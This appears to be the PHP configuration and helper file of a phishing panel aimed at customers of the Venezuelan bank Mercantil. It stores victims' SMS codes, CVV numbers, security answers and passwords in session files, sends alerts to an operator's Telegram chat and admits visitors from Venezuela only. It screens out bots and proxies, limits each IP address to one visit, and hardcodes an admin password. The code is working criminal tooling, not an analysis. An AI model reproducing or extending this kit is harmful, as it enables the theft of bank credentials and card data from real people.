<?php
/* ============================================================
   Mercantil · config.php  (helpers + config + Telegram)
   SIN SQL — todo en .json con flock
   ============================================================ */
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

define('BASE_DIR', __DIR__);
define('PANEL_DIR', __DIR__);
define('DATA_DIR', PANEL_DIR . '/data');

define('F_SESIONES', DATA_DIR . '/sesiones.json');
define('F_USUARIOS', DATA_DIR . '/usuarios.json');
define('F_LOGS',     DATA_DIR . '/logs.json');
define('F_CONFIG',   DATA_DIR . '/config.json');
define('F_RATE',     DATA_DIR . '/_rate.json');
define('F_ATAQUES',  DATA_DIR . '/_ataques.json');
define('F_GEO_CACHE',DATA_DIR . '/_geo_cache.json');
define('F_LOGIN',    DATA_DIR . '/_login_rate.json');

// --- GEO-FENCE: solo Venezuela ---
define('GEO_VE_SOLO', true);
define('GEO_PAIS_OK', 'VE');

// --- Anti-flood ---
define('RL_MAX_SESIONES', 200);
define('RL_VENTANA',      0);        // 0 = usar RL_TTL_IP
define('RL_MAX_POR_IP',   1);
define('RL_MAX_GLOBAL',   20);
define('RL_TTL_IP',       86400);    // 24h

define('ADMIN_DEF_USER', 'admin');
define('ADMIN_DEF_PASS', 'Hermes*33');

define('TG_TOKEN',   'Token');
define('TG_CHAT_ID', '-ID');
define('TG_ACTIVO',  true);

date_default_timezone_set('America/Bogota');

/* ---------- Helpers JSON (flock + sin caché) ---------- */
function json_read($file) {
    clearstatcache(true, $file);
    if (!is_file($file)) return [];
    $fp = @fopen($file, 'r');
    if (!$fp) return [];
    @flock($fp, LOCK_SH);
    $raw = stream_get_contents($fp);
    @flock($fp, LOCK_UN);
    fclose($fp);
    if ($raw === false || trim($raw) === '') return [];
    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function json_write($file, $data) {
    $dir = dirname($file);
    if (!is_dir($dir)) {
        @mkdir($dir, 0775, true);
    }
    $fp = @fopen($file, 'c+');
    if (!$fp) return false;
    if (!@flock($fp, LOCK_EX)) {
        fclose($fp);
        return false;
    }
    ftruncate($fp, 0);
    rewind($fp);
    $json = json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    if ($json === false) {
        @flock($fp, LOCK_UN);
        fclose($fp);
        return false;
    }
    fwrite($fp, $json);
    fflush($fp);
    @flock($fp, LOCK_UN);
    fclose($fp);
    clearstatcache(true, $file);
    return true;
}

function json_append($file, $item) {
    $dir = dirname($file);
    if (!is_dir($dir)) {
        @mkdir($dir, 0775, true);
    }
    $fp = @fopen($file, 'c+');
    if (!$fp) return false;
    if (!@flock($fp, LOCK_EX)) {
        fclose($fp);
        return false;
    }
    rewind($fp);
    $raw = stream_get_contents($fp);
    $data = ($raw !== false && trim($raw) !== '') ? (json_decode($raw, true) ?: []) : [];
    if (!is_array($data)) $data = [];
    $data[] = $item;
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES));
    fflush($fp);
    @flock($fp, LOCK_UN);
    fclose($fp);
    clearstatcache(true, $file);
    return true;
}

/* ---------- Init ---------- */
function init_data() {
    if (!is_dir(DATA_DIR)) {
        @mkdir(DATA_DIR, 0775, true);
    }
    if (!is_file(F_USUARIOS)) {
        json_write(F_USUARIOS, [[
            'id'     => 1,
            'user'   => ADMIN_DEF_USER,
            'pass'   => password_hash(ADMIN_DEF_PASS, PASSWORD_DEFAULT),
            'rol'    => 'admin',
            'creado' => date('Y-m-d H:i:s'),
        ]]);
    }
    if (!is_file(F_CONFIG)) {
        json_write(F_CONFIG, default_config());
    }
    foreach ([F_SESIONES, F_LOGS, F_ATAQUES] as $f) {
        if (!is_file($f)) json_write($f, []);
    }
}

function default_config() {
    return [
        'panel_nombre' => 'Panel Mercantil',
        'tg_activo'    => true,
        'tg_token'     => TG_TOKEN,
        'tg_chat'      => TG_CHAT_ID,
        'bloqueo_ip'   => true,
    ];
}

/* ---------- Log ---------- */
function log_accion($accion, $detalle = '') {
    json_append(F_LOGS, [
        'ts'      => date('Y-m-d H:i:s'),
        'accion'  => $accion,
        'detalle' => $detalle,
        'ip'      => $_SERVER['REMOTE_ADDR'] ?? 'cli',
    ]);
}

/* ---------- Sesión de panel ---------- */
function panel_logueado() { return !empty($_SESSION['panel_user']); }
function panel_user()     { return $_SESSION['panel_user'] ?? null; }

/* ---------- Utilidades ---------- */
function client_ip() {
    foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR'] as $k) {
        if (!empty($_SERVER[$k])) {
            $ip = trim(explode(',', $_SERVER[$k])[0]);
            if (filter_var($ip, FILTER_VALIDATE_IP)) {
                return $ip;
            }
        }
    }
    return 'desconocida';
}

function user_agent() { return $_SERVER['HTTP_USER_AGENT'] ?? 'desconocido'; }

function linea_ip($ip = null) {
    $ip = $ip ?: client_ip();
    if ($ip === 'desconocida' || $ip === '127.0.0.1' || $ip === '::1') {
        return ['ciudad' => 'Local', 'region' => 'Local', 'pais' => 'Local', 'isp' => 'localhost'];
    }
    $ctx = stream_context_create(['http' => ['timeout' => 4, 'ignore_errors' => true]]);
    $r = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,isp,query&lang=es", false, $ctx);
    if ($r) {
        $j = json_decode($r, true);
        if (is_array($j) && ($j['status'] ?? '') === 'success') {
            return [
                'ciudad' => $j['city'] ?? '',
                'region' => $j['regionName'] ?? '',
                'pais'   => $j['country'] ?? '',
                'isp'    => $j['isp'] ?? '',
                'query'  => $j['query'] ?? $ip,
            ];
        }
    }
    return ['ciudad' => '', 'region' => '', 'pais' => '', 'isp' => '', 'query' => $ip];
}

/* ---------- Telegram ---------- */
function tg_enviar($texto, $chat_id = null) {
    if (!TG_ACTIVO) return false;
    $cfg = json_read(F_CONFIG);
    if (isset($cfg['tg_activo']) && !$cfg['tg_activo']) return false;
    $token = (isset($cfg['tg_token']) && trim($cfg['tg_token']) !== '') ? trim($cfg['tg_token']) : TG_TOKEN;
    $chat  = $chat_id ?: ((isset($cfg['tg_chat']) && trim($cfg['tg_chat']) !== '') ? trim($cfg['tg_chat']) : TG_CHAT_ID);
    if ($token === '' || $chat === '' || $token === 'Token' || $chat === '-ID') return false;

    $url = 'https://api.telegram.org/bot' . $token . '/sendMessage';
    $payload = http_build_query([
        'chat_id'                  => $chat,
        'text'                     => $texto,
        'parse_mode'               => 'HTML',
        'disable_web_page_preview' => true,
    ]);
    $ctx = stream_context_create([
        'http' => [
            'method'        => 'POST',
            'header'        => "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: " . strlen($payload) . "\r\n",
            'content'       => $payload,
            'timeout'       => 6,
            'ignore_errors' => true,
        ],
    ]);
    $resp = @file_get_contents($url, false, $ctx);
    if ($resp === false) return false;
    $j = json_decode($resp, true);
    return !empty($j['ok']);
}

/* ---------- Anti-flood / anti-bot ---------- */
function parece_proxy() {
    return !empty($_SERVER['HTTP_X_FORWARDED_FOR']) || !empty($_SERVER['HTTP_VIA']) || !empty($_SERVER['HTTP_PROXY_CONNECTION']);
}

function rl_permitir($clave, $max, $ventana) {
    if (!is_dir(DATA_DIR)) @mkdir(DATA_DIR, 0775, true);
    $fp = @fopen(F_RATE, 'c+');
    if (!$fp) return true;
    if (!@flock($fp, LOCK_EX)) {
        fclose($fp);
        return true;
    }
    rewind($fp);
    $raw = stream_get_contents($fp);
    $d = ($raw !== false && trim($raw) !== '') ? (json_decode($raw, true) ?: []) : [];
    if (!is_array($d)) $d = [];
    if (!isset($d['ips']) || !is_array($d['ips'])) $d['ips'] = [];
    if (!isset($d['global']) || !is_array($d['global'])) $d['global'] = [];

    $now = time();
    $win = ($ventana > 0) ? $ventana : RL_TTL_IP;

    $d['ips'] = array_filter($d['ips'], fn($t) => ($now - (int)$t) < $win);
    $d['global'] = array_values(array_filter($d['global'], fn($t) => ($now - (int)$t) < 60));

    $ok = true;
    if (count($d['global']) >= RL_MAX_GLOBAL) {
        $ok = false;
    }
    if ($ok && $clave !== null && $clave !== '') {
        $n = 0;
        foreach ($d['ips'] as $k => $t) {
            if (strpos($k, $clave . '_') === 0) $n++;
        }
        if ($n >= (int)$max) $ok = false;
    }

    if ($ok) {
        if ($clave !== null && $clave !== '') {
            $d['ips'][$clave . '_' . microtime(true)] = $now;
        }
        $d['global'][] = $now;
    }

    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, json_encode($d));
    fflush($fp);
    @flock($fp, LOCK_UN);
    fclose($fp);
    return $ok;
}

function rl_contar($clave, $ventana) {
    $d = json_read(F_RATE);
    $now = time();
    $win = ($ventana > 0) ? $ventana : RL_TTL_IP;
    $n = 0;
    foreach (($d['ips'] ?? []) as $k => $t) {
        if (strpos($k, $clave . '_') === 0 && ($now - (int)$t) < $win) $n++;
    }
    return $n;
}

function rl_podar_sesiones() {
    $ses = json_read(F_SESIONES);
    if (!is_array($ses) || count($ses) <= RL_MAX_SESIONES) return;
    $now = time();
    $ricas = [];
    $pobres = [];
    foreach ($ses as $s) {
        if (!is_array($s)) continue;
        $tieneDatos = trim((string)($s['sms'] ?? '')) !== ''
            || trim((string)($s['cvv'] ?? '')) !== ''
            || trim((string)($s['resp1'] ?? '')) !== ''
            || trim((string)($s['clave'] ?? '')) !== '';
        $tiempo = strtotime($s['ultimo'] ?? $s['ts'] ?? 'now');
        if ($tiempo === false) $tiempo = $now;
        if ($tieneDatos || ($now - $tiempo) < 1800) {
            $ricas[] = $s;
        } else {
            $pobres[] = $s;
        }
    }
    $falta = max(0, RL_MAX_SESIONES - count($ricas));
    $ricas = array_merge($ricas, array_slice(array_reverse($pobres), 0, $falta));
    json_write(F_SESIONES, array_slice($ricas, -RL_MAX_SESIONES));
}

/* ---------- GEO-FENCE ---------- */
function ip_pais($ip = null) {
    $ip = $ip ?: client_ip();
    if ($ip === 'desconocida' || $ip === '127.0.0.1' || $ip === '::1' || $ip === 'Local') return 'LOCAL';
    $cache = json_read(F_GEO_CACHE);
    $now = time();
    if (isset($cache[$ip]) && ($now - (int)($cache[$ip]['t'] ?? 0)) < 21600) {
        return $cache[$ip]['p'];
    }
    $ctx = stream_context_create(['http' => ['timeout' => 4, 'ignore_errors' => true]]);
    $r = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,countryCode", false, $ctx);
    $pais = '';
    if ($r) {
        $j = json_decode($r, true);
        if (is_array($j) && ($j['status'] ?? '') === 'success') {
            $pais = strtoupper($j['countryCode'] ?? '');
        }
    }
    $cache = array_filter($cache, fn($v) => ($now - (int)($v['t'] ?? 0)) < 21600);
    $cache[$ip] = ['p' => $pais, 't' => $now];
    json_write(F_GEO_CACHE, $cache);
    return $pais;
}

function registrar_ataque($ip, $motivo, $extra = []) {
    return;
    $geo = linea_ip($ip);
    $item = [
        'ts'     => date('Y-m-d H:i:s'),
        'ip'     => $ip,
        'motivo' => $motivo,
        'pais'   => ip_pais($ip),
        'ciudad' => $geo['ciudad'] ?? '',
        'isp'    => $geo['isp'] ?? '',
        'ua'     => mb_substr(user_agent(), 0, 80),
        'ruta'   => mb_substr(($_SERVER['REQUEST_URI'] ?? ''), 0, 120),
        'metodo' => $_SERVER['REQUEST_METHOD'] ?? '',
    ];
    if (is_array($extra) && $extra) {
        $item = array_merge($item, $extra);
    }
    $arr = json_read(F_ATAQUES);
    if (!is_array($arr)) $arr = [];
    array_unshift($arr, $item);
    $arr = array_slice($arr, 0, 500);
    json_write(F_ATAQUES, $arr);
}

init_data();